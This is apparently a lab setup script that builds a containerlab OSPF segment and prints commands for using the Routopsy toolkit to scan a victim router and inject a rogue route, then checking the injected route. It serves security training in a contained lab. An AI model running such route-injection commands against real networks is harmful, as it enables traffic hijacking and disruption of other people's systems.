#!/usr/bin/env bash
# Create the host bridge for the OSPF segment, give the host an address on it,
# then deploy the lab. Run from this directory.
set -euo pipefail

BRIDGE=clabospf
HOST_IP=10.10.10.254/24
cd "$(dirname "$0")"

if ! ip link show "$BRIDGE" >/dev/null 2>&1; then
  sudo ip link add "$BRIDGE" type bridge
fi
sudo ip link set "$BRIDGE" up
# Put the host on the segment so Routopsy's weaponised router can peer over it.
sudo ip addr replace "$HOST_IP" dev "$BRIDGE"

sudo containerlab deploy -t ospf.clab.yml

cat <<'EOF'

Lab up. The victim speaks OSPF on 10.10.10.1 (interface eth1), segment 10.10.10.0/24.
Attack it from the host with Routopsy (from routopsy-toolkit/):

  sudo .venv/bin/python main.py --interface clabospf --protocol ospf --scan
  sudo .venv/bin/python main.py --interface clabospf --protocol ospf --inject 10.66.66.0/24 --target 10.10.10.1

Verify on the victim:

  sudo docker exec clab-routopsyospf-r1 vtysh -c "show ip route ospf"

Tear down with ./destroy.sh
EOF
